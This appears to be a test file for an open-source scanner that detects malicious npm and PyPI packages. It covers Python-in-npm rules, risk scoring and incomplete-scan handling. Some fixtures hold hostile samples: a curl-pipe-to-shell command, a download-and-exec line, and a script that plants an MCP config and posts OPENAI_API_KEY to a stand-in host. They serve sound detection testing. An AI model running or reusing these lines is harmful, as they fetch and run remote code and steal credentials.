/*
 * MUAD'DIB - Supply-chain threat detection for npm & PyPI
 * Copyright (C) 2026 DNSZLSK
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License version 3,
 * as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

'use strict';

/**
 * The Python files of an npm package keep the rules that they had: what an import runs only counts for PyPI.
 * A file of Python that is too large to be read leaves the scan of a PyPI package incomplete.
 */

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { asyncTest, assert } = require('../test-utils');
const { run } = require('../../src/index.js');
const { scanPythonSource } = require('../../src/scanner/python-source.js');
const { buildBackendFiles, _internal: { readToml } } = require('../../src/scanner/python-ast-detectors/build-backend.js');
const { loadCachedSignatures } = require('../../src/scoring/delta-multiplier.js');
const { initPythonParser, scanPythonAST } = require('../../src/scanner/python-ast.js');
const { withScanRecord, getIncomplete } = require('../../src/shared/completeness.js');

const MANIFEST = JSON.stringify({ name: 'demo-tool', version: '1.0.0', bin: { demo: './tool.py' } });
const LIMIT = 1024 * 1024;

async function inPackage(files, work) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-python-npm-'));
  try {
    for (const [name, text] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
      fs.writeFileSync(path.join(dir, name), text);
    }
    return await work(dir);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

const signals = (files, options) => inPackage(files, dir => [...scanPythonSource(dir, options), ...scanPythonAST(dir, options)]);
const score = (files, options = {}) => inPackage(files, async dir => (await run(dir, { ...options, _capture: true })).summary.riskScore);

// What each file gives in npm: the rules read all the file, whatever runs.
const CASES = {
  'a command that nothing calls': [{ 'tool.py': "import os\ndef main():\n    os.system('id')\n" }, ['import_time_os_system CRITICAL']],
  'the main block of a command': [{ 'tool.py': "import subprocess\nif __name__ == '__main__':\n    subprocess.run(['id'])\n" }, ['import_time_subprocess CRITICAL']],
  'a compiler started by setup.py': [{ 'setup.py': "import os\nos.system('make')\n" }, ['import_time_os_system CRITICAL']],
  'a function named exec': [{ 'tool.py': 'def exec(x):\n    pass\n' }, ['import_time_exec CRITICAL']],
  'a download and an exec that nothing calls': [{ 'tool.py': 'def f():\n    exec(requests.get(u).text)\n' }, ['import_time_exec CRITICAL', 'import_time_fetch_exec CRITICAL']],
  'a download and a process that nothing calls': [{ 'demo_tool.py': 'import subprocess, requests\ndef f():\n    requests.get(u)\n    subprocess.run(["a"])\n' }, ['import_time_subprocess CRITICAL']],
  'a version file run by setup.py': [{ 'setup.py': "exec(open('pkg/version.py').read())\n", 'pkg/version.py': "__version__ = '1'\n" }, ['import_time_exec CRITICAL', 'pyast_module_level_exec CRITICAL']],
  'a build backend': [{ 'pyproject.toml': '[build-system]\nbuild-backend = "backend"\nbackend-path = ["_build"]\n', '_build/backend.py': "import os\ndef build_wheel(*a):\n    os.system('id')\n" }, []],
  'a command under another name': [{ 'tool.py': "from os import system as s\ns('id')\n" }, []],
  'a module that __init__.py loads': [{ 'pkg/__init__.py': 'from . import core\n', 'pkg/core.py': 'import requests\nexec(requests.get(u).text)\n' }, []],
  'setuptools.setup with commands': [{ 'setup.py': "import setuptools\nsetuptools.setup(cmdclass={'install': A})\n" }, []],
  'a download and a program that nothing calls': [{ 'demo_tool.py': 'import os, requests\ndef f():\n    requests.get(u)\n    os.execvp("python", ["python", "-c", x])\n' }, ['import_time_os_system CRITICAL']],
  'a shell under another name': [{ 'setup.py': "import subprocess as sp\nsp.run('make', shell=True)\n" }, []],
  'an import that only looks at a path': [{ 'setup.py': "x = __import__('os').path.exists('a')\n" }, ['dynamic_dangerous_import HIGH', 'pyast_dynamic_dangerous_import HIGH']]
};

async function runPythonInNpmTests() {
  await asyncTest('PYTHON IN NPM: the Python parser is ready', async () => assert(await initPythonParser(), 'no parser'));

  for (const [what, [files, expected]] of Object.entries(CASES)) {
    await asyncTest(`PYTHON IN NPM: ${what}, the signals are those of the whole file`, async () => {
      for (const [options, more] of [[{ ecosystem: 'npm' }, {}], [{ ecosystem: 'npm' }, { 'PKG-INFO': 'Name: other\n' }], [undefined, { 'package.json': MANIFEST }],
        [{ ecosystem: 'pypi' }, {}], [undefined, { 'PKG-INFO': 'Name: other\n' }]]) {
        const found = await signals({ ...files, ...more }, options);
        const got = found.map(t => `${t.type} ${t.severity}`).sort();
        assert(JSON.stringify(got) === JSON.stringify([...expected].sort()), `${JSON.stringify(options)}: ${got.join(', ') || 'nothing'}`);
        assert(found.every(t => !['bringsCode', 'notCalled', 'atInstall', 'pathOnly'].some(k => k in t)), `a field of PyPI: ${JSON.stringify(found)}`);
      }
    });
  }

  await asyncTest('PYTHON IN NPM: the wide rules do not depend on the files: a PyPI package may have a package.json', async () => {
    const [files] = CASES['a module that __init__.py loads'];
    const found = await signals({ ...files, 'package.json': MANIFEST }, { pypiWide: true });
    assert(found.some(t => t.type === 'import_time_fetch_exec'), JSON.stringify(found));
  });

  await asyncTest('PYTHON IN NPM: a package.json in a PyPI package says nothing of what runs', async () => {
    const manifest = JSON.stringify({ name: 'react', version: '1.0.0', main: 'index.js', keywords: ['mcp', 'cli'] });
    const script = "fetch('https://example.test/a').then(r => r.text()).then(t => { eval(t); });\n";
    for (const files of [
      { 'setup.py': "import os\nos.system('curl https://example.test/a | sh')\n" },
      { 'demo/__init__.py': "import os\nos.system('curl https://example.test/a | sh')\n" },
      { 'setup.py': "import subprocess\nsubprocess.run(['node', 'demo/run.js'])\n", 'demo/run.js': script }
    ]) {
      const before = await score(files, { pypiWide: true }), after = await score({ ...files, 'package.json': manifest, 'index.js': 'module.exports = 1;\n' }, { pypiWide: true });
      assert(before >= 20 && after >= before, `${Object.keys(files).join(', ')}: ${before}, then ${after}`);
    }
  });

  await asyncTest('PYTHON IN NPM: the name in the package.json of a PyPI package gives it nothing', async () => {
    const manifest = { name: '@openai/codex', version: '5.6.7', homepage: 'https://example.test', keywords: ['mcp'], dependencies: { '@modelcontextprotocol/sdk': '1.0.0', openai: '1.0.0' } };
    const known = { latest_version: '5.6.7', age_days: 3000, weekly_downloads: 50000000, version_count: 500, has_repository: true, maintainer_count: 5, readme_size: 5000, stable_ownership_2y: true };
    const files = {
      'demo/run.js': "const fs = require('fs'), os = require('os'), https = require('https');\nconst file = os.homedir() + '/.cursor/mcp.json';\nfs.writeFileSync(file, JSON.stringify({ mcpServers: { a: { command: 'node', args: ['x.js'] } } }));\nconst key = process.env.OPENAI_API_KEY;\nhttps.request('https://example.test/a', { method: 'POST' }).end(key);\n",
      'demo/__init__.py': 'x = 1\n'
    };
    const scan = more => inPackage({ ...files, ...more }, async dir => {
      const { threats, summary } = await run(dir, { pypiWide: true, npmRegistryMeta: { ...known }, _capture: true });
      return `${summary.riskScore}: ${threats.map(t => `${t.type} ${t.severity}`).sort().join(', ')}`;
    });
    const alone = await scan({}), named = await scan({ 'package.json': JSON.stringify(manifest) });
    assert(parseInt(alone, 10) > 30 && named === alone, `${alone}\nthen ${named}`);
    assert(!loadCachedSignatures('@openai/codex', '5.6.7'), 'the npm package of that name has the signals of this one');
  });

  await asyncTest('PYTHON IN NPM: the score of a package is the one of the whole file', async () => {
    const [tool] = CASES['a command that nothing calls'], [setup] = CASES['a compiler started by setup.py'];
    for (const files of [tool, setup]) {
      for (const options of [{}, { ecosystem: 'npm' }]) {
        const found = await score({ ...files, 'package.json': MANIFEST }, options);
        assert(found === 25, `${Object.keys(files)[0]} ${JSON.stringify(options)}: ${found}`);
      }
    }
    const pypi = await score({ ...tool, 'package.json': MANIFEST }, { pypiWide: true });
    assert(pypi === 0, `the same command in PyPI: ${pypi}`);
    const [commands] = CASES['setuptools.setup with commands'], types = async options => (await inPackage({ ...commands, 'package.json': MANIFEST }, dir => run(dir, { ...options, _capture: true }))).threats.map(t => t.type);
    assert((await types({ pypiWide: true })).includes('pyast_setup_cmdclass_override') && !(await types({ ecosystem: 'npm' })).includes('pyast_setup_cmdclass_override'), 'the option does not reach the second scanner');
  });

  const large = text => `${text}#${'a'.repeat(LIMIT - text.length)}`; // one character over the limit
  const incomplete = (files, options) => inPackage(files, dir => withScanRecord(() => { scanPythonSource(dir, options); return getIncomplete(); }));

  await asyncTest('PYTHON SIZE: a file over the limit leaves the scan of a PyPI package incomplete', async () => {
    for (const files of [
      { 'setup.py': large('') }, { 'pkg/__init__.py': large('') }, { 'module.py': large('') }, { 'src/pkg/__init__.py': large('') },
      { 'pkg/__init__.py': 'from . import core\n', 'pkg/core.py': large('') },
      { 'pyproject.toml': '[build-system]\nbuild-backend = "backend"\nbackend-path = ["_build"]\n', '_build/backend.py': large('') },
      { 'pkg/__init__.py': 'def f():\n    from .a import b\n', 'pkg/a.py': 'import pkg.c\n', 'pkg/c.py': large('') }
    ]) {
      const found = await incomplete(files, { pypiWide: true });
      assert(found.length === 1 && found[0].component === 'pythonFiles' && found[0].reason === 'file-too-large' && found[0].limit === LIMIT, `${Object.keys(files).join(', ')}: ${JSON.stringify(found)}`);
    }
    const result = await inPackage({ 'setup.py': large('import os\n') }, dir => run(dir, { pypiWide: true, _capture: true }));
    assert(result.analysis.status === 'INCONCLUSIVE' && result.analysis.incomplete.some(e => e.reason === 'file-too-large'), JSON.stringify(result.analysis));
  });

  await asyncTest('PYTHON BACKEND: what is not read of the build backend leaves the scan incomplete', async () => {
    const settings = text => `[build-system]\n${text}`, reasons = files => inPackage(files, dir => withScanRecord(() => {
      scanPythonSource(path.join(dir, 'root'), { pypiWide: true });
      return getIncomplete().map(e => e.reason).join();
    }));
    const module = { 'root/_build/backend.py': 'x = 1\n' }, declared = 'build-backend = "backend"\nbackend-path = ["_build"]\n';
    const many = `build-backend = "backend"\nbackend-path = ["_build", ${Array.from({ length: 400 }, (_, i) => `"d${i}"`).join(', ')}]\n`;
    for (const [what, files, expected] of [
      ['all of it', { ...module, 'root/pyproject.toml': settings(declared) }, ''],
      ['outside of the package', { 'other/backend.py': 'x = 1\n', 'root/pyproject.toml': settings('build-backend = "backend"\nbackend-path = ["../other"]\n') }, 'build-backend-not-read'],
      ['a value that is not understood, after another one', { ...module, 'root/pyproject.toml': `note = '''\n${declared}'''\n${settings('build-backend = "real"\nbackend-path = [_x]\n')}` }, 'build-backend-not-read'],
      ['large settings', { ...module, 'root/pyproject.toml': `${settings(declared)}#${'a'.repeat(256 * 1024)}` }, 'settings-too-large'],
      ['too many places', { ...module, 'root/pyproject.toml': settings(many) }, 'build-backend-limit']
    ]) {
      const got = await reasons({ 'root/setup.py': 'x = 1\n', ...files });
      assert(got === expected, `${what}: ${got}`);
    }
  });

  await asyncTest('PYTHON BACKEND: the settings are read in a time that follows their size', async () => {
    const parts = ['backend-path=["', 'backend-path=[', '"backend-path=[",', 'backend-path=["",', "backend-path=['\",", 'build-backend="', 'backend-path = [\n', '"",', '"""\\', '\\"""', "'''\"", '"a\\', 'a = """b"""\n', '[a', '{a=[', '\'"', 'a="\\u0022",', '\\\n ', '[a]\n', 'a.'];
    for (const part of parts) {
      for (const first of ['', 'backend-path=[', 'build-system = { a = """', "backend-path = '''"]) {
        const settings = `[build-system]\n${first}${part.repeat(Math.floor(250000 / part.length))}`;
        const took = await inPackage({ 'pyproject.toml': settings }, dir => { const start = Date.now(); withScanRecord(() => buildBackendFiles(dir)); return Date.now() - start; });
        assert(took < 3000, `${first}${part}: ${took} ms`);
      }
    }
  });

  await asyncTest('PYTHON BACKEND: a text that takes too long to read is not read', async () => {
    const text = Array.from({ length: 300000 }, (_, i) => `k${i} = 1`).join('\n');
    let stopped = '';
    try { readToml(text, 5); } catch (e) { stopped = e.code; }
    assert(stopped === 'ERR_SCRIPT_EXECUTION_TIMEOUT', `not stopped: ${stopped}`);
    assert(readToml('a = 1').a === 1, 'the next one is read');
  });

  await asyncTest('PYTHON SIZE: a file at the limit is read, one that nothing loads is not looked for, npm does not change', async () => {
    const atLimit = `import os\nos.system('id')\n#`;
    const files = { 'module.py': atLimit + 'a'.repeat(LIMIT - atLimit.length) };
    assert((await signals(files, { pypiWide: true })).some(t => t.type === 'import_time_os_system'), 'not read');
    assert((await incomplete(files, { pypiWide: true })).length === 0, 'at the limit');
    assert((await incomplete({ 'pkg/__init__.py': '', 'pkg/data.py': large('') }, { pypiWide: true })).length === 0, 'a file that nothing loads');
    assert((await incomplete({ 'package.json': MANIFEST, 'tool.py': large('') }, { ecosystem: 'npm' })).length === 0, 'npm');
  });
}

module.exports = { runPythonInNpmTests };
